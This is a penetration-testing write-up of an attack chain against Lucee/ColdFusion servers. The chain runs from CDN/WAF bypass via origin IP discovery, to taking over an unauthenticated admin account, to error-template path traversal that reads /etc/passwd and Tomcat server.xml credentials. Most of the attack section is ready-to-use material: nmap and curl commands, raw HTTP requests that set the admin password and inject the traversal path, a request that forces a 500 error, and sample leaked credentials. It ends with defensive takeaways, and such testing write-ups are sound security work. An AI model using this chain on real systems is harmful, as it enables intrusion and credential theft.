# CDN/WAF Origin IP Bypass to Admin Interface LFI via Error Template Path Traversal

## Overview

P2 multi-step chain: CDN/WAF evasion + unauth Lucee admin access + error-template traversal → LFI.

**Chain:**
1. Directory bruteforcing → `/cfapps/` leaks server FS path in errors
2. Direct payload blocked by CDN/WAF
3. Origin IP discovered via passive recon → bypasses WAF
4. Lucee admin accepts unauth password reset on first access
5. Lucee error-mapping accepts arbitrary FS path for 500-error template
6. Trigger 500 → server renders traversal target → exposes `/etc/passwd`, `server.xml`, creds

---

## Indicators of Vulnerability

- Target hosts ColdFusion/Lucee (`.cfm`, `/lucee/`, `/CFIDE/`, `/cfadmin/` respond)
- Errors include full FS path disclosure (stack traces with `/usr/share/tomcat/...`)
- CDN/WAF bypassable via direct origin IP (origin not locked to CDN egress IPs)
- Lucee admin (`/lucee/lucee/admin/server.cfm`) reachable on origin, prompts initial password setup

---

## Stage 1 — Origin IP Discovery and WAF Bypass

```bash
# Confirm public hostname behind CDN
nmap -p80,443 target.example.com

# Probe suspected origin IP
nmap -p80,443 -sV origin.target.example.com
# Expected: Apache Tomcat banner

# Verify origin serves same app
curl https://origin.target.example.com/cfapps/ -k
curl https://target.example.com/cfapps/
```

**Origin discovery (passive):**
1. Censys + Shodan for apex domain in TLS cert SANs
2. DNS history via SecurityTrails / ViewDNS (records predating CDN)
3. SPF/TXT DNS records — origin IPs sometimes listed
4. Subdomain enumeration: staging, dev, mail → often direct to origin
5. Compare `Server`, `X-Powered-By` headers between CDN + suspected origin

---

## Stage 2 — Unauthenticated Lucee Admin Access

```
# Browse to Lucee admin — if no password set, setup form shown
https://origin.target.example.com/lucee/lucee/admin/server.cfm
# Set password (e.g. admin321)

# Log in to web-context admin
https://origin.target.example.com/lucee/lucee/admin/web.cfm
```

Note: some deployments use `/lucee/admin/server.cfm`. Try both.

**Unauth POST:**
```http
POST /lucee/lucee/admin/server.cfm HTTP/1.1
Host: origin.target.example.com
Content-Type: application/x-www-form-urlencoded

lucee_new_password=admin321&lucee_new_password2=admin321&submit=save
```

---

## Stage 3 — Error Template Path Traversal (LFI)

```
# Navigate to error-mapping settings
https://origin.target.example.com/lucee/lucee/admin/web.cfm?action=server.error

# Change 500-error template from /lucee/templates/error/error.cfm to:
../../../../../../../../../../etc/passwd
# Save
```

```http
POST /lucee/lucee/admin/web.cfm?action=server.error HTTP/1.1
Host: origin.target.example.com
Cookie: <admin session cookie>
Content-Type: application/x-www-form-urlencoded

template500=../../../../../../../../../../etc/passwd&submit=save
```

```bash
# Trigger 500 — server renders traversal target as error page
curl -sk -X GET \
  "https://origin.target.example.com/lucee/lucee/admin/web.cfm?action=debugging.logs&action2=detail&id=INVALID_ID_TO_FORCE_500" \
  -b "CFID=...; CFTOKEN=..."
# HTTP 500 body contains /etc/passwd
```

**Escalate to credentials:**
```
# Change template to:
../../../../../../../../usr/share/tomcat/conf/server.xml
# Trigger 500 → server.xml with DB connection strings, LDAP bind creds
```

---

## Example server.xml credential exposure

```xml
<Resource name="jdbc/AppDB" auth="Container" type="javax.sql.DataSource"
          username="appuser" password="S3cr3tP@ss!" .../>
<Realm className="org.apache.catalina.realm.JNDIRealm"
       connectionURL="ldap://internal-ldap.corp:389"
       connectionName="cn=binduser,dc=corp,dc=internal"
       connectionPassword="LdapB!ndP@ss" .../>
```

---

## Key Takeaways

- Lock down origin IPs: accept only from CDN/WAF egress ranges; unprotected origin = WAF invalidated
- Never deploy Lucee without admin password — "set on first access" = critical misconfig
- Restrict admin interface: Lucee/ColdFusion admins not reachable from internet
- Validate file-path inputs: admin settings accepting FS path restricted to configured base
- Full chain: path disclosure → WAF bypass → unauth admin → error template LFI → cred theft. Each link low-severity; chained = P2/Critical
- Similar patterns: Adobe ColdFusion `onError`, custom servlet error mappings
